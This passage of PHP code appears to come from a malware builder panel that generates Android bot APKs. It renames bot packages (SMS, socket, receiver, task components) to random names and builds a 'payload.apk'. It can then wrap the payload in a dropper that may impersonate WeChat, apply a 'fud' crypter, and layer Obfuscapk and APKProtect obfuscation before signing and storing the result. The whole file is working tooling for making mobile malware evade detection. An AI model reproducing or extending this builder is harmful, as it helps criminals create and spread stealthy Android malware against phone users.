shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/receiverss /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$receiverss}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/receiverss/{$receiverss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/receiverss/{$receiverss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/receiverss/{$receiverss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/receiverss/{$receiverss}/g' {} +");

#servicesp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/servicesp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$servicesp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/servicesp/{$servicesp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/servicesp/{$servicesp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/servicesp/{$servicesp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/servicesp/{$servicesp}/g' {} +");


#smsp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/smsp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$smsp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/smsp/{$smsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/smsp/{$smsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/smsp/{$smsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/smsp/{$smsp}/g' {} +");


#socketsp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/socketsp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$socketsp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/socketsp/{$socketsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/socketsp/{$socketsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/socketsp/{$socketsp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/socketsp/{$socketsp}/g' {} +");

#taskssv
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$commandp}/taskssv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$commandp}/{$taskssv}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/taskssv/{$taskssv}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/taskssv/{$taskssv}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/taskssv/{$taskssv}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/taskssv/{$taskssv}/g' {} +");

#utilsss
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$commandp}/utilsss /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$commandp}/{$utilsss}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/utilsss/{$utilsss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/utilsss/{$utilsss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/utilsss/{$utilsss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/utilsss/{$utilsss}/g' {} +");



#BuildAPK

shell_exec("cd tmp/scr/ && ./gradlew assembleRelease --stacktrace");
system("cd /var/www/html/tmp/scr/ && ./gradlew --stop");

system("mkdir /var/www/html/Obfuscapk/src/rel/ && mkdir /var/www/html/Obfuscapk/src/rel/tmp");
system("cp -r /var/www/html/tmp/scr/app/build/outputs/apk/release/app-release.apk /var/www/html/Obfuscapk/src/rel/payload.apk");


# BuildOnSecureDropper
if ($securedropper === '76') {

    if (file_exists('tmpdropper')) {
        shell_exec('rm -rf tmpdropper');
    }
	
    mkdir('tmpdropper', 0777);
    chmod('tmpdropper', 0777);

    shell_exec('mkdir /var/www/html/tmpdropper/tmps');
    shell_exec('mkdir /var/www/html/tmpdropper/apk');
    system("java -jar /var/www/html/apktool_2.6.1.jar empty-framework-dir d /home/apk/STUB.apk -o /var/www/html/tmpdropper/stub");

    system("sed -i 's/%NAMEAPP%/{$nameapp}/g' /var/www/html/tmpdropper/stub/res/values/strings.xml");
    system("sed -i 's/%INCCORP%/{$nameapp}/g' /var/www/html/tmpdropper/stub/res/values/strings.xml");

    $dsdsdd = "/var/www/html/tmp/scr/app/src/main/java/com/{$packageapptwo}";
    if (!file_exists($dsdsdd)) {
        system("sed -i 's/package/com\\.tencent\\.mm/g' /var/www/html/tmpdropper/stub/smali/com/appd/instll/hrsvwzyyutuphjdguhyxdiqxwwdslv3.smali");
        system("sed -i 's/packagetwo/com\\.tencent\\.mm/g' /var/www/html/tmpdropper/stub/smali/com/appd/instll/oenrdiegotlzdjtdwyaogwdnjjrodp4.smali");
    } else {
        system("sed -i 's/package/com\\.{$packageapptwo}\\.{$packageappone}/g' /var/www/html/tmpdropper/stub/smali/com/appd/instll/hrsvwzyyutuphjdguhyxdiqxwwdslv3.smali");
        system("sed -i 's/packagetwo/com\\.{$packageapptwo}\\.{$packageappone}/g' /var/www/html/tmpdropper/stub/smali/com/appd/instll/oenrdiegotlzdjtdwyaogwdnjjrodp4.smali");
    }
    
    system("rm /var/www/html/Obfuscapk/src/rel/payload.apk");    

    system("convert /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png -resize 400x400 /var/www/html/tmpdropper/stub/res/drawable/myicon.png");
   
    system("rm /var/www/html/tmpdropper/stub/assets/childapp.apk");        

    system("mv /var/www/html/tmp/scr/app/build/outputs/apk/release/app-release.apk /var/www/html/tmpdropper/stub/assets/childapp.apk");
          

    system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/tmpdropper/stub/ -o /var/www/html/tmpdropper/tmps/apktmp.apk");

    signApkV2V3('/var/www/html/tmpdropper/tmps/apktmp.apk');

    system("mv /var/www/html/tmpdropper/tmps/apktmp.apk /var/www/html/Obfuscapk/src/rel/payload.apk");
}
#CryptAPK
if ($cryptapk === '162') {

    if (file_exists('tmpcrypt')) {
        shell_exec('rm -rf tmpcrypt');
    }
	
    mkdir('tmpcrypt', 0777);
    chmod('tmpcrypt', 0777);

    shell_exec('mkdir /var/www/html/tmpcrypt/tmps');
    shell_exec('mkdir /var/www/html/tmpcrypt/apk');
    system("java -jar /var/www/html/apktool_2.6.1.jar empty-framework-dir d /var/www/html/Obfuscapk/src/rel/payload.apk -o /var/www/html/tmpcrypt/stub");	
    system("rm /var/www/html/Obfuscapk/src/rel/payload.apk");	
    system("rsync -av /home/apk/fud/ /var/www/html/tmpcrypt/stub/smali/com");		
    system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/tmpcrypt/stub/ -o /var/www/html/tmpcrypt/tmps/apkprotect.apk");			
    signApkV2V3('/var/www/html/tmpcrypt/tmps/apkprotect.apk');	
    system("mv /var/www/html/tmpcrypt/tmps/apkprotect.apk /var/www/html/Obfuscapk/src/rel/payload.apk");	
}	


#Obsuf
if ($obsufapk === '47') {
system("cd /var/www/html/Obfuscapk/src/ && python3 -m obfuscapk.cli -p --use-aapt2 -w /var/www/html/Obfuscapk/src/rel/tmp -o MethodRename $gotoParametr $AssetEncryptionParametr $RebuildParametr $NewAlignmentParametr $NewSignatureParametr $RandomManifestParametr $LibEncryptionParametr $CallIndirectionParametr $MethodOverloadParametr $ResStringEncryptionParametr $ArithmeticBranchParametr $ReflectionParametr $ReorderParametr /var/www/html/Obfuscapk/src/rel/payload.apk");
system("rm /var/www/html/Obfuscapk/src/rel/payload.apk");
system("java -jar /var/www/html/apktool_2.6.1.jar b /var/www/html/Obfuscapk/src/rel/tmp/payload/ -o /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");	
signApkV2V3('/var/www/html/Obfuscapk/src/rel/payloadobsuf.apk');
}	


#APKProtect
if ($apkprotect === '123') {
	
    if (file_exists('tmpapkprotect')) {
        shell_exec('rm -rf tmpapkprotect');
    }	
	
    mkdir('tmpapkprotect', 0777);
    chmod('tmpapkprotect', 0777);
	shell_exec('mkdir /var/www/html/tmpapkprotect/apk');
	system("mv /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk /var/www/html/tmpapkprotect/apk/");
	system("mv /var/www/html/Obfuscapk/src/rel/payload.apk /var/www/html/tmpapkprotect/apk/");
	system("rm /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");
	system("rm /var/www/html/Obfuscapk/src/rel/payload.apk");
	system("java -jar /var/www/html/APKProtect.jar x -i /var/www/html/tmpapkprotect/apk/payloadobsuf.apk -o /var/www/html/tmpapkprotect/apk/apkprotect.apk");	
	system("java -jar /var/www/html/APKProtect.jar x -i /var/www/html/tmpapkprotect/apk/payload.apk -o /var/www/html/tmpapkprotect/apk/apkprotectst.apk");	
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotect.apk');
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotectst.apk');	
	system("mv /var/www/html/tmpapkprotect/apk/apkprotectst.apk /var/www/html/Obfuscapk/src/rel/payload.apk");
	system("mv /var/www/html/tmpapkprotect/apk/apkprotect.apk /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");	
	
}	

#APKProtect2
if ($apkprotecttwo === '256') {
	
    if (file_exists('tmpapkprotect')) {
        shell_exec('rm -rf tmpapkprotect');
    }	
	
    mkdir('tmpapkprotect', 0777);
    chmod('tmpapkprotect', 0777);
	shell_exec('mkdir /var/www/html/tmpapkprotect/apk');
	system("mv /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk /var/www/html/tmpapkprotect/apk/");
	system("mv /var/www/html/Obfuscapk/src/rel/payload.apk /var/www/html/tmpapkprotect/apk/");
	system("rm /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");
	system("rm /var/www/html/Obfuscapk/src/rel/payload.apk");
	system("java -jar /var/www/html/APKProtect.jar p -i /var/www/html/tmpapkprotect/apk/payloadobsuf.apk -o /var/www/html/tmpapkprotect/apk/apkprotect.apk");	
	system("java -jar /var/www/html/APKProtect.jar p -i /var/www/html/tmpapkprotect/apk/payload.apk -o /var/www/html/tmpapkprotect/apk/apkprotectst.apk");	
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotect.apk');
    signApkV2V3('/var/www/html/tmpapkprotect/apk/apkprotectst.apk');	
	system("mv /var/www/html/tmpapkprotect/apk/apkprotectst.apk /var/www/html/Obfuscapk/src/rel/payload.apk");
	system("mv /var/www/html/tmpapkprotect/apk/apkprotect.apk /var/www/html/Obfuscapk/src/rel/payloadobsuf.apk");	
	
}	

@mkdir('/home/apks/apklist', 0755, true);
if (file_exists('/var/www/html/Obfuscapk/src/rel/payloadobsuf.apk')) {
    rename('/var/www/html/Obfuscapk/src/rel/payloadobsuf.apk', "/home/apks/apklist/{$apk}");
} elseif (file_exists('/var/www/html/Obfuscapk/src/rel/payload.apk')) {
    signApkV2V3('/var/www/html/Obfuscapk/src/rel/payload.apk');
    rename('/var/www/html/Obfuscapk/src/rel/payload.apk', "/home/apks/apklist/{$apk}");
}



?>